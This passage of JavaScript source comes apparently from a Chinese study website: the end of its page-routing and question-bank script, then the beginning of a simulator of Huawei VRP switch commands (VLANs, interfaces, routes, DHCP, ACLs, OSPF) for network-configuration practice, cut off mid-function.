          setTimeout(function () { cp.textContent = "码 " + code; }, 1300);
        };
        if (navigator.clipboard && navigator.clipboard.writeText) {
          navigator.clipboard.writeText(code).then(ok, function () {});
        } else {
          try {
            var ta = document.createElement("textarea");
            ta.value = code;
            document.body.appendChild(ta);
            ta.select();
            document.execCommand("copy");
            document.body.removeChild(ta);
            ok();
          } catch (x) {}
        }
        return;
      }
      var c = t.closest ? t.closest("[data-clcat]") : null;
      if (c) {
        CLOUD.cat = c.getAttribute("data-clcat");
        var all = root.querySelectorAll("[data-clcat]");
        for (var i = 0; i < all.length; i++) all[i].classList.toggle("on", all[i] === c);
        clPaint();
      }
    });
    var si = document.getElementById("clSearch");
    if (si) si.addEventListener("input", function () {
      clearTimeout(CLOUD.t);
      var v = si.value;
      CLOUD.t = setTimeout(function () { CLOUD.q = v; clPaint(); }, 200);
    });
    if ((location.hash || "").indexOf("cloud") >= 0 || window.__LD_ENTRY_MOD__) clBoot(clPaint);
    [260, 900].forEach(function (ms) {
      setTimeout(function () {
        if (CLOUD.d) return;
        var dv = document.body.getAttribute("data-view") || "";
        if (dv === "cloud" || window.__LD_ENTRY_MOD__ || (location.hash || "").indexOf("cloud") >= 0) clBoot(clPaint);
      }, ms);
    });
    window.addEventListener("hashchange", function () {
      if ((location.hash || "").indexOf("cloud") >= 0) clBoot(clPaint);
    });
  }
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", clBind);
  else clBind();
  window.__LD_OPEN_CLOUD = function () { clBoot(clPaint); };



  /* 导入库归入“我的上传”（E）：别的对话投进来的库不在 CASES 白名单里，
     不补这一例的话 /b/<库>/ 落地时找不到所属例，整页停在空壳。
     放在这里跑：store / bankList / caseOf 都已就绪。 */
  try {
    (function () {
      var bl = bankList(), up = [];
      for (var i = 0; i < bl.length; i++) {
        if (caseOf(bl[i]) === "E" && bl[i].key !== "cloud") up.push(bl[i].key);
      }
      if (!up.length) return;
      if (!CASES.E) CASES.E = { name: "我的上传", sub: "别的对话投递进来的题库", banks: [], tracks: ["general"] };
      for (var j = 0; j < up.length; j++) {
        if (CASES.E.banks.indexOf(up[j]) < 0) CASES.E.banks.push(up[j]);
      }
    })();
  } catch (e) {
    if (window.console && console.warn) console.warn("upload case init failed", e);
  }

  /* 模块独立页（/m/<模块>/）：落地即显示该模块，可带子模式与卷 */
  try {
    var _em = window.__LD_ENTRY_MOD__;
    if (_em) {
      var _mod = typeof _em === "string" ? _em : (_em.mod || "plat");
      var _tries = 0, _done = false;
      var _pick = function () {
        /* 独立页只切视图，不写 hash：地址栏保持可直接分享的真实路径 */
        if (window.__LD_APPLY) { try { window.__LD_APPLY(_mod); } catch (e) {} }
        else if (window.__LD_SHOW) { try { window.__LD_SHOW(_mod); } catch (e) {} }
        else if (_tries++ < 12) { setTimeout(_pick, 150); return; }
        else location.hash = _mod; /* 兜底：路由脚本一直没就绪时才用 */
        if (_done) return;
        _done = true;
        if (_em.sub) {
          var sb = document.querySelector('[data-lm="' + _em.sub + '"]');
          if (sb) sb.click();
        }
        if (_em.drill) {
          /* 定位到 WPS 菜单定位练习：等渲染好再滚动高亮，全程不写 hash */
          var dt = 0;
          var findDrill = function () {
            var d = document.getElementById("w2Drill");
            if (d) {
              try { d.scrollIntoView({ block: "center" }); } catch (e) { d.scrollIntoView(); }
              d.classList.add("hl");
              setTimeout(function () { d.classList.remove("hl"); }, 1600);
            } else if (dt++ < 12) setTimeout(findDrill, 150);
          };
          setTimeout(findDrill, 300);
        }
        if (_em.vol) {
          /* 独立页进来自动开卷：路由切模块时会先把全屏层收起，所以开一次、再补一次 */
          setTimeout(function () { rdOpen(_em.vol); }, 900);
          setTimeout(function () {
            var o = document.getElementById("readerOv");
            if (o && o.hidden) rdOpen(_em.vol);
          }, 2200);
        }
        if (_em.bank && window.__LD_OPEN_BANK) setTimeout(function () { window.__LD_OPEN_BANK(_em.bank); }, 320);
        if (_em.know && window.__LD_OPEN_KNOW) setTimeout(function () { window.__LD_OPEN_KNOW(); }, 320);
        if (_em.pg) {
          /* 篇式练习的独立页：打开就落到那一卷的第一节（或上次读到的地方） */
          setTimeout(function () { if (window.__LD_OPEN_PG) window.__LD_OPEN_PG(_em.pg); }, 900);
          setTimeout(function () {
            var o = document.getElementById("pgOv");
            if (o && o.hidden && window.__LD_OPEN_PG) window.__LD_OPEN_PG(_em.pg);
          }, 2200);
        }
      };
      setTimeout(_pick, 420);
    }
  } catch (e) {}


  /* 平台层 + 虚练台（代码在 site/platform.js，构建时拼在前面） */
  try {
    if (window.__BOOT_PLATFORM) window.__BOOT_PLATFORM({ DATA: DATA, esc: esc });
  } catch (e) {
    if (window.console && console.warn) console.warn("platform boot failed", e);
  }

})();

﻿/* ==========================================================================
   灵度工坊 · VRP 命令行模拟器 v0.1
   照 eNSP / VRP 的视图与命令行为实现：用户视图 <Huawei> → 系统视图 [Huawei]
   → 接口视图 [Huawei-GigabitEthernet0/0/1]。判分看设备状态，不看命令文本。
   ========================================================================== */
(function () {
  var escF = function (s) {
    return String(s == null ? "" : s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  };

  var KEY = "ld.vrp.v2";
  var TERM_MAX = 400;

  /* ---------------- 设备模型 ---------------- */
  function blankDev() {
    return {
      sysname: "Huawei",
      saved: false,
      view: "user",
      ctx: null,
      vlans: { "1": { name: "default" } },
      ifs: {
        "GigabitEthernet0/0/1": { kind: "eth", link: "access", pvid: 1, allow: [1], shut: false, desc: "", ip: null, mask: 0 },
        "GigabitEthernet0/0/2": { kind: "eth", link: "access", pvid: 1, allow: [1], shut: false, desc: "", ip: null, mask: 0 },
        "GigabitEthernet0/0/3": { kind: "eth", link: "access", pvid: 1, allow: [1], shut: false, desc: "", ip: null, mask: 0 },
        "GigabitEthernet0/0/4": { kind: "eth", link: "access", pvid: 1, allow: [1], shut: false, desc: "", ip: null, mask: 0 },
        "Vlanif1": { kind: "vlanif", vlan: 1, ip: null, mask: 0, shut: false, desc: "" }
      },
      routes: [],
      dhcp: { enable: false, pools: {} },
      acls: {},
      ospf: null,
      hist: []
    };
  }

  var D = blankDev();
  var done = {};
  var cur = 0;

  function loadState() {
    try {
      var j = JSON.parse(localStorage.getItem(KEY) || "{}");
      if (j.done) done = j.done;
      if (j.sc) SC = j.sc;
      if (j.dev && j.dev.ifs) {
        D = j.dev;
        D.view = "user";
        D.ctx = null;
        /* 旧存档补字段：device 模型升版后不至于 undefined */
        D.hist = D.hist || [];
        D.dhcp = D.dhcp || { enable: false, pools: {} };
        D.dhcp.pools = D.dhcp.pools || {};
        D.acls = D.acls || {};
        if (D.ospf === undefined) D.ospf = null;
        D.routes = (D.routes || []).map(function (r) {
          if (r.pref === undefined) r.pref = 60;
          return r;
        });
      }
    } catch (e) {}
  }
  function saveState() {
    try {
      localStorage.setItem(KEY, JSON.stringify({
        done: done, sc: SC, dev: {
          sysname: D.sysname, saved: D.saved, vlans: D.vlans, ifs: D.ifs, routes: D.routes,
          dhcp: D.dhcp, acls: D.acls, ospf: D.ospf
        }
      }));
    } catch (e) {}
  }

  /* ---------------- 工具 ---------------- */
  function kw(tok, word) {
    tok = String(tok == null ? "" : tok).toLowerCase();
    word = String(word).toLowerCase();
    return tok.length > 0 && word.indexOf(tok) === 0;
  }
  function ip2n(s) {
    var p = String(s).split(".");
    if (p.length !== 4) return null;
    var n = 0;
    for (var i = 0; i < 4; i++) {
      var v = parseInt(p[i], 10);
      if (!(v >= 0 && v <= 255)) return null;
      n = n * 256 + v;
    }
    return n;
  }
  function n2ip(n) {
    return [(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join(".");
  }
  function maskToPrefix(m) {
    var n = ip2n(m);
    if (n === null) return null;
    var p = 0, seen0 = false;
    for (var i = 31; i >= 0; i--) {
      var b = (n >>> i) & 1;
      if (b === 1) { if (seen0) return null; p++; } else seen0 = true;
    }
    return p;
  }
  function prefixToMask(p) {
    if (p === 0) return "0.0.0.0";
    return n2ip((0xffffffff << (32 - p)) >>> 0);
  }
  function sameNet(a, b, p) {
    var na = ip2n(a), nb = ip2n(b);
    if (na === null || nb === null) return false;
    var m = p === 0 ? 0 : (0xffffffff << (32 - p)) >>> 0;
    return ((na & m) >>> 0) === ((nb & m) >>> 0);
  }
  function ifaceShort(n) {
    return n.replace("GigabitEthernet", "GE").replace("Vlanif", "Vlanif");
  }
  function normIface(s) {
    var t = String(s || "").replace(/\s+/g, "");
    var m = t.match(/^(g|ge|gi|gig|giga|gigab|gigabi|gigabit|gigabitet|gigabitethernet)0\/0\/([1-4])(?:\.(\d+))?$/i);
    if (m) return "GigabitEthernet0/0/" + m[2] + (m[3] ? "." + parseInt(m[3], 10) : "");
    m = t.match(/^(eth-trunk|ethtrunk|eth|trunk)(\d+)$/i);
    if (m) return "Eth-Trunk" + parseInt(m[2], 10);
    m = t.match(/^(vlanif|vlan)(\d+)$/i);
    if (m) return "Vlanif" + parseInt(m[2], 10);
    m = t.match(/^(lo|loop|loopback)(\d*)$/i);
    if (m) return "LoopBack" + (m[2] || "0");
    return null;
  }

  var VLIMIT = 4094;
  function portCarries(ifc, vid) {
    if (ifc.shut) return false;
    if (ifc.kind === "trunkif" && (!ifc.members || !ifc.members.length)) return false;
    if (ifc.link === "access") return ifc.pvid === vid;
    if (ifc.link === "trunk") return ifc.allow.indexOf(vid) > -1;
    if (ifc.link === "hybrid") return ifc.allow.indexOf(vid) > -1 || ifc.pvid === vid;
    return false;
  }
  function vlanifUp(name) {
    var f = D.ifs[name];
    if (!f || f.shut || !f.ip) return false;
    var v = f.vlan;
    var any = false;
    Object.keys(D.ifs).forEach(function (k) {
      var g = D.ifs[k];
      if ((g.kind === "eth" || g.kind === "trunkif") && !g.ethTrunk && portCarries(g, v)) any = true;
    });
    return any;
  }
  function allIPv4() {
    var out = [];
    Object.keys(D.ifs).forEach(function (k) {
      var f = D.ifs[k];
      if (f.ip && !f.shut) out.push({ n: k, ip: f.ip, p: f.mask, v: f.kind === "vlanif" ? f.vlan : null, up: f.kind === "vlanif" ? vlanifUp(k) : true });
    });
    return out;
  }

  /* ---------------- 输出 ---------------- */
  function promptStr() {
    if (D.view === "user") return "<" + D.sysname + ">";
    if (D.view === "system") return "[" + D.sysname + "]";
    if (D.view === "acl") return "[" + D.sysname + "-acl-" + D.ctx + "]";
    if (D.view === "ospf") return "[" + D.sysname + "-ospf-" + (D.ospf ? D.ospf.pid : 1) + "]";
    if (D.view === "ospfarea") return "[" + D.sysname + "-ospf-" + (D.ospf ? D.ospf.pid : 1) + "-area-" + D.ospf.areas[D.ctx].aid + "]";
    return "[" + D.sysname + "-" + D.ctx + "]";
  }
  function errUnrec(cmd) { return "Error: Unrecognized command found at '" + cmd + "' position."; }
  function errIncomplete(cmd) { return "Error: Incomplete command found at '" + cmd + "' position."; }
  function errWrong(cmd) { return "Error: Wrong parameter found at '" + cmd + "' position."; }

  /* ---------------- 命令实现 ---------------- */
  function showVersion() {
    return [
      "Huawei Versatile Routing Platform Software",
      "VRP (R) software, Version 5.170 (S5700 V200R019C00SPC500)",
      "Copyright (C) 2012-2019 Huawei Technologies Co., Ltd.",
      "HUAWEI S5700-28C-EI Routing Switch uptime is 0 day, 0 hour, 3 minutes",
      "",
      "S5700-28C-EI         : uptime is 0 day, 0 hour, 3 minutes",
      "        StartupTime 2026/12/10  09:00:00",
      "        Memory     Size : 512M  Flash  Size : 64M",
      "",
      "        System Name  : " + D.sysname,
      "        System Mac   : 4C1F-CC2C-0E4D"
    ].join("\n");
  }

  function showConfig() {
    var L = ["#", "!Software Version V200R019C00SPC500", "sysname " + D.sysname, "#"];
    if (D.dhcp && D.dhcp.enable) L.push("dhcp enable", "#");
    Object.keys(D.vlans).sort(function (a, b) { return a - b; }).forEach(function (v) {
      if (v === "1") return;
      L.push("vlan " + v);
      if (D.vlans[v].name && D.vlans[v].name !== "default") L.push(" name " + D.vlans[v].name);
      L.push("#");
    });
    Object.keys(D.ifs).forEach(function (k) {
      var f = D.ifs[k];
      if (f.kind === "eth") {
        var need = f.link !== "access" || f.pvid !== 1 || f.shut || f.desc || f.ethTrunk || f.nat || f.filterIn;
        if (!need) return;
        L.push("interface " + k);
        if (f.desc) L.push(" description " + f.desc);
        if (f.ethTrunk) L.push(" eth-trunk " + f.ethTrunk.replace("Eth-Trunk", ""));
        if (f.link !== "access") L.push(" port link-type " + f.link);
        if (f.link === "access" && f.pvid !== 1) L.push(" port default vlan " + f.pvid);
        if (f.link === "trunk") L.push(" port trunk allow-pass vlan " + compressVlan(f.allow));
        if (f.nat) L.push(" nat outbound " + f.nat);
        if (f.filterIn) L.push(" traffic-filter inbound acl " + f.filterIn);
        if (f.shut) L.push(" shutdown");
        L.push("#");
      } else if (f.kind === "trunkif") {
        L.push("interface " + k);
        if (f.mode === "lacp") L.push(" mode lacp");
        if (f.link !== "access") L.push(" port link-type " + f.link);
        if (f.link === "trunk") L.push(" port trunk allow-pass vlan " + compressVlan(f.allow));
        L.push("#");
      } else if (f.kind === "sub") {
        L.push("interface " + k);
        if (f.desc) L.push(" description " + f.desc);
        if (f.dot1q) L.push(" dot1q termination vid " + f.dot1q);
        if (f.ip) L.push(" ip address " + f.ip + " " + prefixToMask(f.mask));
        if (f.arp) L.push(" arp broadcast enable");
        L.push("#");
      } else if (f.kind === "vlanif") {
        var pool = D.dhcp && D.dhcp.pools ? D.dhcp.pools[k] : null;
        if (f.vlan === 1 && !f.ip && !pool) return;
        L.push("interface " + k);
        if (f.desc) L.push(" description " + f.desc);
        if (f.ip) L.push(" ip address " + f.ip + " " + prefixToMask(f.mask));
        if (pool) {
          if (pool.select) L.push(" dhcp select " + pool.select);
          if (pool.dns && pool.dns.length) L.push(" dhcp server dns-list " + pool.dns.join(" "));
        }
        if (f.shut) L.push(" shutdown");
        L.push("#");
      }
    });
    D.routes.forEach(function (r) {
      L.push("ip route-static " + r.dst + " " + r.mask + " " + r.nh +
        ((r.pref && r.pref !== 60) ? " preference " + r.pref : ""));
      L.push("#");
    });
    Object.keys(D.acls).forEach(function (id) {
      L.push("acl number " + id);
      D.acls[id].rules.forEach(function (r) {
        L.push(" rule " + r.id + " " + r.action + (r.any ? " source any" : (r.src ? " source " + r.src + " " + r.wild : "")));
      });
      L.push("#");
    });
    if (D.ospf) {
      L.push("ospf " + D.ospf.pid);
      if (D.ospf.routerId) L.push(" router-id " + D.ospf.routerId);
      Object.keys(D.ospf.areas).forEach(function (a) {
        L.push(" area " + D.ospf.areas[a].aid);
        D.ospf.areas[a].nets.forEach(function (n) { L.push("  network " + n.net + " " + n.wild); });
      });
      L.push("#");
    }
    L.push("return");
    return L.join("\n");
  }
  function compressVlan(a) {
    var v = a.slice().sort(function (x, y) { return x - y; });
    var out = [], i = 0;
    while (i < v.length) {
      var j = i;
      while (j + 1 < v.length && v[j + 1] === v[j] + 1) j++;
      out.push(i === j ? String(v[i]) : v[i] + " to " + v[j]);
      i = j + 1;
    }
    return out.join(" ");
  }

  function showVlan() {
    var rows = ["VID  Status  Property  Ports", "---------------------------------------"];
    Object.keys(D.vlans).sort(function (a, b) { return a - b; }).forEach(function (v) {
      var ports = [];
      Object.keys(D.ifs).forEach(function (k) {
        var f = D.ifs[k];
        if ((f.kind === "eth" && !f.ethTrunk) || f.kind === "trunkif") {
          if (portCarries(f, parseInt(v, 10))) ports.push(ifaceShort(k));
        }
      });
      rows.push(padR(v, 5) + " " + "enable  default   " + (ports.length ? ports.join(", ") : "-"));
    });
    return rows.join("\n");
  }
  function padR(s, n) { s = String(s); while (s.length < n) s += " "; return s; }
  function padL(s, n) { s = String(s); while (s.length < n) s = " " + s; return s; }

  function showIfBrief() {
    var L = ["PHY: Physical", "*down: administratively down", "#down: The status is down", "",
      "Interface                 PHY     Protocol  InUti OutUti   inErrors  outErrors"];
    Object.keys(D.ifs).forEach(function (k) {
      var f = D.ifs[k];
      var phy = f.shut ? "*down" : "up";
      var proto = f.kind === "vlanif" ? (vlanifUp(k) ? "up" : "down") : (f.shut ? "down" : "up");
      L.push(padR(k, 26) + padR(phy, 8) + padR(proto, 10) + "0%    0%       0         0");
    });
    return L.join("\n");
  }

  function showRouting() {
    var L = ["Route Flags: R - relay, D - download to fib", "------------------------------------------------------------------------------",
      "Routing Tables: Public", "         Destinations : " + (D.routes.length + allIPv4().length) + "       Routes : " + (D.routes.length + allIPv4().length), "",
      "Destination/Mask    Proto   Pre  Cost      Flags NextHop         Interface", ""];
    allIPv4().forEach(function (x) {
      if (x.v !== null && !x.up) return;
      var m = prefixToMask(x.p);
      L.push(padR(x.ip.replace(/\.\d+$/, ".0") + "/" + x.p, 20) + "Direct  0    0           D   " + padR(x.ip, 16) + x.n);
    });
    L.push(padR("127.0.0.0/8", 20) + "Direct  0    0           D   127.0.0.1       InLoopBack0");
    D.routes.slice().sort(function (a, b) { return (a.pref || 60) - (b.pref || 60); }).forEach(function (r) {
      var p = maskToPrefix(r.mask);
      var isDef = r.dst === "0.0.0.0";
      L.push(padR(r.dst + "/" + (p === null ? 32 : p), 20) + "Static  " + padR(r.pref || 60, 5) +
        "0           " + (isDef ? "RD  " : "D   ") + padR(r.nh, 16) + r.iface);
    });
    return L.join("\n");
  }

  function showAcl(id) {
    var ac = D.acls[String(id)];
    if (!ac) return "Error: The ACL does not exist.";
    var L = [ac.type + " ACL " + id + ", 1 rule"];
    L.push("Acl's step is 5");
    ac.rules.forEach(function (r) {
      L.push("  rule " + r.id + " " + r.action + (r.any ? " source any" : (r.src ? " source " + r.src + " " + r.wild : "")));
    });
    if (!ac.rules.length) L.push("  (no rule)");
    return L.join("\n");
  }

  function showOspf() {
    var o = D.ospf;
    if (!o) return "Info: The OSPF process is not running.";
    var L = ["OSPF Process " + o.pid + " with Router ID " + (o.routerId || "(auto)"),
      " Area: " + Object.keys(o.areas).map(function (a) { return o.areas[a].aid; }).join(", ")];
    Object.keys(o.areas).forEach(function (a) {
      o.areas[a].nets.forEach(function (n) {
        L.push("  area " + o.areas[a].aid + " : network " + n.net + " " + n.wild);
      });
    });
    return L.join("\n");
  }

  function showIpPool() {
    if (!D.dhcp || !D.dhcp.enable) return "Info: The DHCP service is disabled.";
    var L = ["  Pool-name        : interface pools", ""];
    var keys = Object.keys(D.dhcp.pools || {});
    if (!keys.length) return "Info: No interface address pool.";
    keys.forEach(function (k) {
      var p = D.dhcp.pools[k];
      L.push("  Interface        : " + k);
      L.push("  Pool type        : interface");
      L.push("  DNS-list         : " + (p.dns && p.dns.length ? p.dns.join(" ") : "-"));
      L.push("");
    });
    return L.join("\n");
  }

  function showEthTrunk() {
    var L = ["Eth-Trunk1's state information is:", "LAG ID: 1                  WorkingMode: " + ((D.ifs["Eth-Trunk1"] || {}).mode === "lacp" ? "LACP" : "NORMAL"),
      "------------------------------------------------------------------------------",
      "PortName                      Status     Weight", ""];
    Object.keys(D.ifs).forEach(function (k) {
      var f = D.ifs[k];
      if (f.kind === "eth" && f.ethTrunk === "Eth-Trunk1") L.push(padR(ifaceShort(k), 30) + "Up         1");
    });
    return L.join("\n");
  }

  function showThis() {
    if (D.view !== "iface") return showConfig();
    var f = D.ifs[D.ctx];
    if (!f) return "#";
    var L = ["interface " + D.ctx];
    if (f.desc) L.push(" description " + f.desc);
    if (f.kind === "eth") {
      L.push(" port link-type " + f.link);
      if (f.link === "access") L.push(" port default vlan " + f.pvid);
      else L.push(" port trunk allow-pass vlan " + compressVlan(f.allow));
      if (f.shut) L.push(" shutdown");
    } else if (f.ip) {
      L.push(" ip address " + f.ip + " " + prefixToMask(f.mask));
    }
    L.push("return");
    return L.join("\n");
  }

  function ping(host) {
    if (ip2n(host) === null) return "Error: Wrong parameter found at '" + host + "' position.";
    var up = allIPv4().filter(function (x) { return x.v === null || x.up; });
    var ok = false, ttl = 255;
    up.forEach(function (x) {
      if (sameNet(x.ip, host, x.p)) { ok = true; ttl = 255; }
    });
    if (!ok) {
      D.routes.forEach(function (r) {
        var p = maskToPrefix(r.mask);
        if (p !== null && sameNet(r.dst, host === r.dst ? host : r.dst, 32) && sameNet(host, r.dst, p)) { ok = true; ttl = 254; }
      });
    }
    var L = ["  PING " + host + ": 56  data bytes, press CTRL_C to break"];
    for (var i = 1; i <= 5; i++) {
      L.push(ok ? "    Reply from " + host + ": bytes=56 Sequence=" + i + " ttl=" + ttl + " time=" + (i + 1) + " ms"
        : "    Request time out");
    }
    L.push("");
    L.push("  --- " + host + " ping statistics ---");
    L.push("    5 packet(s) transmitted");
    L.push(ok ? "    5 packet(s) received" : "    0 packet(s) received");
    L.push("    " + (ok ? "0.00%" : "100.00%") + " packet loss");
    if (ok) L.push("    round-trip min/avg/max = " + 1 + "/" + 4 + "/" + 6 + " ms");
    return L.join("\n");
  }

  /* ---------------- 命令处理 ---------------- */
  var OUT = "", ERR = "", VIEW_CHANGED = false;

  function out(s) { OUT += (OUT ? "\n" : "") + s; }
  function bad(s) { ERR += (ERR ? "\n" : "") + s; }

  function enterView(v, ctx) {
    D.view = v; D.ctx = ctx || null; VIEW_CHANGED = true;
  }

  function handle(tokens) {
    OUT = ""; ERR = ""; VIEW_CHANGED = false;
    var t = tokens[0] || "";
    var p = tokens[1] || "";
    var p2 = tokens[2] || "";

    /* ---- 全视图通用 ---- */
    if (kw(t, "quit")) {
      if (D.view === "iface") enterView("system");
      else if (D.view === "system") enterView("user");
      else if (D.view === "acl" || D.view === "ospf") enterView("system");
      else if (D.view === "ospfarea") enterView("ospf");
      return;
    }
    if (kw(t, "return")) { if (D.view !== "user") enterView("user"); return; }
    if (kw(t, "display")) return doDisplay(tokens.slice(1));
    if (kw(t, "save")) {
      out("The current configuration will be written to the device.");
      out("Are you sure to continue?[Y/N]:");
      D.pendingSave = true;
      return;
    }
    if (kw(t, "ping")) { out(ping(p)); return; }

    /* ---- 用户视图 ---- */
    if (D.view === "user") {
      if (kw(t, "system-view")) { enterView("system"); return; }
      if (kw(t, "reset")) { out("Warning: All configuration will be reset to the default. Continue? [Y/N]:"); D.pendingReset = true; return; }
      bad(errUnrec(t));
      return;
    }

    /* ---- 系统视图 ---- */
    if (D.view === "system") {
      if (kw(t, "sysname")) {
        if (!p) { bad(errIncomplete(t)); return; }
        D.sysname = tokens.slice(1).join(" ");
        return;
      }
      if (kw(t, "vlan")) {
        if (kw(p, "batch")) {
          var ids = [];
          tokens.slice(2).forEach(function (x) {
            var mm = String(x).match(/^(\d+)(?:to(\d+))?$/i);
            if (!mm) return;
            var a = parseInt(mm[1], 10), b = mm[2] ? parseInt(mm[2], 10) : a;
            for (var i = a; i <= b && i <= VLIMIT; i++) ids.push(i);
          });
          if (!ids.length) { bad(errIncomplete(t)); return; }
          ids.forEach(function (i) { D.vlans[String(i)] = D.vlans[String(i)] || { name: "VLAN" + pad3(i) }; });
          out("Info: This operation may take a few seconds. Please wait for a moment...done.");
          return;
        }
        var vv = parseInt(p, 10);
        if (!(vv >= 1 && vv <= VLIMIT)) { bad(errWrong(p || t)); return; }
        D.vlans[String(vv)] = D.vlans[String(vv)] || { name: "VLAN" + pad3(vv) };
        if (kw(p2, "name") && tokens[3]) D.vlans[String(vv)].name = tokens[3];
        return;
      }
      if (kw(t, "interface")) {
        var nm = normIface(p2 ? p + p2 : p);
        if (!nm) { bad(errWrong(p || t)); return; }
        if (!D.ifs[nm]) {
          if (/^Vlanif/.test(nm)) {
            var vid = parseInt(nm.replace("Vlanif", ""), 10);
            D.ifs[nm] = { kind: "vlanif", vlan: vid, ip: null, mask: 0, shut: false, desc: "" };
          } else if (/^LoopBack/.test(nm)) {
            D.ifs[nm] = { kind: "loop", ip: null, mask: 0, shut: false, desc: "" };
          } else if (/^Eth-Trunk/.test(nm)) {
            D.ifs[nm] = {
              kind: "trunkif", link: "access", pvid: 1, allow: [1], shut: false, desc: "",
              ip: null, mask: 0, members: [], mode: "manual"
            };
          } else if (/\.\d+$/.test(nm)) {
            var pa = nm.replace(/\.\d+$/, "");
            if (!D.ifs[pa]) { bad(errWrong(p || t)); return; }
            D.ifs[nm] = {
              kind: "sub", parent: pa, vid: parseInt(nm.replace(/^.*\./, ""), 10),
              ip: null, mask: 0, shut: false, desc: "", dot1q: 0, arp: false
            };
          } else { bad(errWrong(p || t)); return; }
        }
        enterView("iface", nm);
        return;
      }
      if (kw(t, "dhcp")) {
        if (!kw(p, "enable")) { bad(errUnrec("dhcp " + p)); return; }
        D.dhcp.enable = true;
        out("Info: The DHCP service is enabled.");
        return;
      }
      if (kw(t, "acl")) {
        var an = parseInt(kw(p, "number") ? (tokens[2] || "") : p, 10);
        if (!(an >= 2000 && an <= 3999)) { bad(errWrong(p || t)); return; }
        var aid = String(an);
        if (!D.acls[aid]) D.acls[aid] = { rules: [], type: an < 3000 ? "basic" : "advanced" };
        enterView("acl", aid);
        return;
      }
      if (kw(t, "ospf")) {
        var pid = parseInt(p, 10) || 1;
        D.ospf = D.ospf || { pid: pid, routerId: "", areas: {} };
        D.ospf.pid = pid;
        D.ospf.areas = D.ospf.areas || {};
        if (kw(tokens[2] || "", "router-id") && tokens[3]) {
          if (ip2n(tokens[3]) === null) { bad(errWrong(tokens[3])); return; }
          D.ospf.routerId = tokens[3];
        }
        enterView("ospf", String(pid));
        return;
      }
      if (kw(t, "ip") && kw(p, "route-static")) {
        var dst = tokens[2], mask = tokens[3], nh = tokens[4];
        if (ip2n(dst) === null) { bad(errWrong(dst || p)); return; }
        var pk = maskToPrefix(mask);
        if (pk === null && /^\d+$/.test(mask || "")) { pk = parseInt(mask, 10); mask = prefixToMask(pk); }
        if (pk === null) { bad(errWrong(mask || p)); return; }
        if (ip2n(nh) === null) { bad(errWrong(nh || p)); return; }
        var pref = 60, pi = tokens.indexOf("preference");
        if (pi > -1) {
          pref = parseInt(tokens[pi + 1], 10);
          if (!(pref >= 1 && pref <= 255)) { bad(errWrong(tokens[pi + 1] || "preference")); return; }
        }
        var ifn = "NULL0";
        allIPv4().forEach(function (x) { if (!ifn || ifn === "NULL0") { if (sameNet(x.ip, nh, x.p)) ifn = x.n; } });
        var dup = false;
        D.routes.forEach(function (r) {
          if (r.dst === dst && r.mask === mask && r.nh === nh) { r.iface = ifn; r.pref = pref; dup = true; }
        });
        if (!dup) D.routes.push({ dst: dst, mask: mask, nh: nh, iface: ifn, pref: pref });
        return;
      }
      if (kw(t, "undo")) return doUndo(tokens.slice(1), "system");
      bad(errUnrec(t));
      return;
    }

    /* ---- 接口视图 ---- */
    if (D.view === "iface") {
      var f = D.ifs[D.ctx];
      if (!f) { enterView("system"); bad(errWrong(t)); return; }
      if (kw(t, "description")) { f.desc = tokens.slice(1).join(" "); return; }
      if (kw(t, "shutdown")) { f.shut = true; return; }
      if (kw(t, "ip") && kw(p, "address")) {
        if (ip2n(p2) === null) { bad(errWrong(p2 || p)); return; }
        var pm = maskToPrefix(tokens[3] || "");
        if (pm === null && /^\d+$/.test(tokens[3] || "")) pm = parseInt(tokens[3], 10);
        if (pm === null) { bad(errWrong(tokens[3] || p)); return; }
        f.ip = p2; f.mask = pm; return;
      }
      if (kw(t, "port")) return doPort(f, tokens.slice(1));
      /* --- 链路聚合：成员口 eth-trunk N --- */
      if (kw(t, "eth-trunk")) {
        var tid = parseInt(p, 10);
        if (!tid) { bad(errWrong(p || t)); return; }
        if (f.kind === "eth") {
          f.ethTrunk = "Eth-Trunk" + tid;
          if (D.ifs[f.ethTrunk]) {
            var tif = D.ifs[f.ethTrunk];
            tif.members = tif.members || [];
            if (tif.members.indexOf(D.ctx) < 0) tif.members.push(D.ctx);
          }
        } else { bad("Error: The interface does not support this configuration."); return; }
        return;
      }
      /* --- 聚合口：mode lacp --- */
      if (kw(t, "mode")) {
        if (f.kind !== "trunkif") { bad(errUnrec("mode " + p)); return; }
        if (!kw(p, "lacp")) { bad(errWrong(p || t)); return; }
        f.mode = "lacp"; return;
      }
      /* --- 子接口：dot1q 封装 --- */
      if (kw(t, "dot1q") && kw(p, "termination")) {
        if (f.kind !== "sub") { bad(errUnrec("dot1q termination " + (tokens[2] || ""))); return; }
        if (!kw(p2, "vid") && !kw(tokens[2] || "", "vid")) { bad(errIncomplete("dot1q termination")); return; }
        var dv = parseInt(tokens[3], 10);
        if (!(dv >= 1 && dv <= VLIMIT)) { bad(errWrong(tokens[3] || "vid")); return; }
        f.dot1q = dv; return;
      }
      if (kw(t, "arp") && kw(p, "broadcast")) {
        if (f.kind !== "sub") { bad(errUnrec("arp broadcast")); return; }
        f.arp = true; return;
      }
      /* --- DHCP 接口地址池 --- */
      if (kw(t, "dhcp")) {
        if (!(D.dhcp && D.dhcp.enable)) { bad("Error: The DHCP service is disabled, please enable it first."); return; }
        if (kw(p, "select") && kw(p2, "interface")) {
          if (f.kind !== "vlanif" && f.kind !== "sub" && f.kind !== "iface") { bad("Error: The interface does not support this configuration."); return; }
          D.dhcp.pools[D.ctx] = D.dhcp.pools[D.ctx] || { select: "interface", dns: [] };
          D.dhcp.pools[D.ctx].select = "interface";
          return;
        }
        if (kw(p, "server") && kw(p2, "dns-list")) {
          var pool = D.dhcp.pools[D.ctx];
          if (!pool) { bad("Error: The DHCP pool does not exist on this interface."); return; }
          var ds = tokens.slice(3);
          if (!ds.length) { bad(errIncomplete("dns-list")); return; }
          ds.forEach(function (d) { if (ip2n(d) !== null && pool.dns.indexOf(d) < 0) pool.dns.push(d); });
          return;
        }
        if (kw(p, "server") && kw(p2, "lease")) {
          var pool2 = D.dhcp.pools[D.ctx];
          if (!pool2) { bad("Error: The DHCP pool does not exist on this interface."); return; }
          pool2.lease = tokens[3] || "day"; return;
        }
        bad(errUnrec("dhcp " + p)); return;
      }
      /* --- NAT 与 ACL 过滤 --- */
      if (kw(t, "nat") && kw(p, "outbound")) {
